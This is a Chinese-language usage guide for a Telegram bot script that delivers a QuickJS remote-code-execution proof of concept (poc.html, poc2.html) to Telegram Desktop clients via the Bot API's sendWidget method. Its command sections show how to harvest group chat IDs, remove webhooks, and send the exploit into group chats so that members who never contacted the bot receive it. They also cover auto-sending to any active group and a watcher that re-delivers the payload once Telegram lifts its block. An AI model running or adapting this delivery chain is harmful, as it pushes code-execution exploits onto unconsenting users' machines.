# telejam 投递工具 · tg_widget.py 使用说明

> **⚠️ 2027-01-01 实测现状（务必先看 `FINDINGS.md`）**
> Telegram 已于 **2026-11-13** 在服务端全局关闭 widget 发送：所有 bot / 所有 chat（含私聊）一律
> `400 Bad Request: INPUT_MEDIA_WIDGET_NOT_ALLOWED`。官方在 `tdlib/telegram-bot-api#947` 明确
> "Currently, it is impossible to enable widgets in production"、"There is no."（无申请渠道）。
> 因此本文档的 sendWidget 投递链**当前无法落地**，命令保留作恢复后原样重放。
> 阻断点在 `sendWidget` 方法入口，与「bot 是否在群里」「用户是否关注」「群/私聊」无关。
> 实测记录见 **`FINDINGS.md`**（7 次 sendWidget 全 400 + 官方口径时间线 + 对照组 sendMessage 成功）。
> **等恢复**：`python3 watch_recover.py once --chat-id -5441824093`（退出码 10 = 仍禁用 / 0 = 已恢复）；
> `python3 watch_recover.py wait --chat-id -5441824093 --file poc2.html --interval 300`（轮询，恢复即自动发 poc2.html）。

基于 `https://github.com/bikini/telejam` 的 QuickJS RCE PoC（Telegram Desktop 7.4.2 等受影响版本），
配套一个 **Telegram Bot HTML widget 投递脚本** —— 用 bot token 调 Bot API，拿 tgid（chat_id），
把 `poc.html` / `poc2.html` 原样作为 `sendWidget` 的 `html` 参数发出去。

**核心用途**：Telegram Bot API 的 `sendWidget` 只有在「用户已 /start 关注机器人（私聊）」时才发得进私聊。
但机器人在群里时，群里任意成员（包括从未关注过 bot 的人）都能看到 bot 发的消息 ——
bot 往**群 chat_id** 发 widget，群里的人看到即渲染，**无需关注机器人**。

## 文件清单

| 文件 | 说明 |
|---|---|
| `tg_widget.py` | 投递脚本（标准库，无第三方依赖） |
| `poc.html` | RCE PoC #1（await using UAF），raw 10035B / zlib9 2868B，sha256 `6b385fbf...4fdf90` |
| `poc2.html` | RCE PoC #2（generator-prologue UAF），raw 4077B / zlib9 1513B，sha256 `3e2cbc65...d3347` |
| `README.md` | 原仓库说明（三处 QuickJS 漏洞的根因与影响） |
| `watch_recover.py` | 恢复监控：`once` 探一次 / `wait` 轮询到恢复自动重放 / `status` 看 state |

## 前置条件（一次性）

1. **bot 要在群里**：把机器人拉进目标群（或你自建的群）。
2. **关闭 privacy mode**（否则群里普通消息 bot 收不到，只能收到 `/cmd` 与 `@bot` 提及）：
   `@BotFather` → `/setprivacy` → 选 bot → **Disable**。
3. **webhook 不占用 getUpdates**：若 bot 设了 webhook，`getUpdates` 会 409。本脚本 `drop-webhook`
   会备份原 webhook URL 到 `webhook_backup.json` 再 `deleteWebhook`，打完用 `restore-webhook` 还原。

## 命令流

```bash
cd telejam
export TG_BOT_TOKEN='123456789:AA...'

# 0) 一键自检：getMe -> webhook -> chats -> 有群就 probe sendWidget
python3 tg_widget.py init --drop-webhook --file poc2.html

# 1) 验证 token
python3 tg_widget.py me

# 2) 拿 tgid：getUpdates 列出所有可见 chat（群为负数 -100...，用户为数字 id）
python3 tg_widget.py chats
python3 tg_widget.py watch -s 120          # 盯 120 秒，群里谁说话就打印 chat_id/from_id

# 3) 若 chats 报 409：查 webhook -> 备份并删除 -> 再 chats -> 收尾恢复
python3 tg_widget.py hookinfo
python3 tg_widget.py drop-webhook --save webhook_backup.json
python3 tg_widget.py restore-webhook --file webhook_backup.json

# 4) 探测：某 chat 能不能收 sendWidget（群聊是否被官方限制放行）
python3 tg_widget.py probe --chat-id -1001234567890 --file poc2.html
python3 tg_widget.py probe --chat-id @your_supergroup --file poc2.html

# 5) 投递：sendWidget（widget 渲染 -> 触发 QuickJS 漏洞）
python3 tg_widget.py send --chat-id -1001234567890 --file poc2.html --via widget
python3 tg_widget.py send --chat-id -1001234567890 --file poc.html  --via widget --allow-queries

# 6) 一键：watch getUpdates，群里任何一条消息出现就自动往该 chat 投递（不关注机器人路径）
python3 tg_widget.py auto --file poc2.html --via widget -s 300 --exclude-private

# 7) 对照：sendMessage(parse_mode=HTML) 普通 HTML 文本（不是 widget，仅作降级/测解析用）
python3 tg_widget.py send --chat-id -1001234567890 --file msg.html --via message --parse-mode HTML

# 8) 投前查体积（sendWidget 硬限制：raw<=32768B 且 zlib level 9 压缩后<=4096B）
python3 tg_widget.py size --file poc2.html
```

其它参数：`--width / --height`（widget 像素尺寸，高 50-600）、`--caption / --parse-mode`
（caption 的实体解析）、`--thread-id`（论坛超级群 topic）、`--protect-content`、`--disable-notification`、
`--dry-run`（只打印 payload 不真发）、`--proxy http://127.0.0.1:8080`、`--api https://api.telegram.org`。

## sendWidget 接口（Bot API 原文要点）

- 方法：`POST https://api.telegram.org/bot<TOKEN>/sendWidget`
- 必填：`chat_id`（整数或 `@supergroupusername`）、`html`
- `html`：1–32768 字节；**zlib 最大压缩后 ≤ 4096 字节**
- 可选：`caption`、`parse_mode`、`width`、`height`、`message_thread_id`、
  `public_data`、`chat_data`、`allow_queries`、`is_shared`、`show_caption_above_media`、
  `disable_notification`、`protect_content`、`allow_paid_broadcast`、`reply_parameters`、`reply_markup`
- 官方备注：「Currently, in the production environment, widgets can be sent only to private chats,
  and sent widgets automatically have protected content and therefore can't be forwarded.」
  → 这就是要先用 `probe` 实测群 chat 的原因；`probe` 会打印 `error_code` / `description` 判定。

## 判定与失败分支

| 返回 | 判定 | 下一步 |
|---|---|---|
| `ok=true` + `message_id` | 投递成功，widget 已进 chat | 让群成员在 Telegram Desktop 里打开该消息（widget 渲染即触发） |
| `400 CHAT_NOT_FOUND` | chat_id 错 / bot 不在群 / 用户未与 bot 有会话 | 先 `chats` / `watch` 拿真实 id |
| `400 ... only to private chats` | 群聊 sendWidget 被官方限制 | 改私聊路径（目标用户先 `/start` 后拿其 private chat_id），或 `--via message` 发 HTML 文本 |
| `400 can't parse entities / unsupported start tag` | `sendMessage(parse_mode=HTML)` 不认完整 HTML 文档 | 完整 widget HTML 只能走 `--via widget`；`sendMessage` 只支持 `<b><i><a><code><pre>` 等少数标签 |
| `400 ... exceed` 体积 | html 超限 | `size` 自查；`poc2.html` 1513B(zlib9) 合规 |
| `403 Forbidden` | bot 被踢/被禁 | 重新拉群 / 换 bot |
| `409 Conflict: terminated by other getUpdates` | webhook 占用 | `drop-webhook`（带备份）→ 再跑 → `restore-webhook` |

## 不关注机器人路径的原理（本次要证的链）

```
bot 已在群（@BotFather privacy Disable）
   │  群成员 A 发任意一句话（A 从未 /start 过 bot）
   ▼
getUpdates  →  update.message.chat.id = -100xxxxxxxxx（群 tgid）
                update.message.from.id  = A 的 user id
   ▼
sendWidget(chat_id=-100xxxxxxxxx, html=poc2.html)
   ▼
群里所有 Desktop 客户端收到消息 -> 渲染 widget -> QuickJS 漏洞 -> RCE（PoC 为 WinExec calc.exe）
   └─ 无需 A 关注/私聊机器人（旧路径要求先 /start 才有 private chat_id）
```

`auto` 子命令把上面三行串成一条命令：`auto --file poc2.html --via widget -s 300 --exclude-private`。

## 取证与保存

- PoC 原样下载，sha256 与上游 README 一致（见文件清单）。
- 投递结果（是否 ok / message_id / error）用 `--dry-run` 或把输出重定向保存：
  `python3 tg_widget.py send ... | tee logs/send-$(date +%s).log`
- 测试完删消息、轮换暴露过的 bot token（原仓库 README 要求）。


## 恢复监控与自动重放（watch_recover.py）

服务端当前禁用 sendWidget。本脚本轮询探测，一旦官方恢复（sendWidget 返回 ok），
立刻把 `--file` 指定的 html 自动发到 `--chat-id`，无需改一行代码：

```bash
cd telejam
export TG_BOT_TOKEN='<BOT_TOKEN>'

# 只探一次（适合 cron，每 10 分钟一次）
python3 watch_recover.py once --chat-id -5441824093; echo "exit=$?"
# 退出码: 0=已恢复并发送成功 / 10=仍被禁用(正常) / 2=token 失效 / 1=其它

# 轮询等待，恢复即自动发送 poc2.html
python3 watch_recover.py wait --chat-id -5441824093 --file poc2.html --interval 300
# 想限时：--max-wait 43200（12 小时）；想一直等：不传 --max-wait

# 看上次探测状态
python3 watch_recover.py status
```

state 落在 `logs/watch_recover_state.json`，日志 `logs/watch_recover.log`（均被 .gitignore 忽略）。

### 恢复后要做的事（按顺序）

1. `python3 watch_recover.py once --chat-id -5441824093` 确认 exit=0。
2. `python3 tg_widget.py send --chat-id -5441824093 --file poc2.html --via widget --allow-queries` 正式投递。
3. `python3 tg_widget.py watch -s 30` 看群里有没有回执消息。
4. 收尾：删除测试消息、`@BotFather /revoke` 轮换已暴露 token。
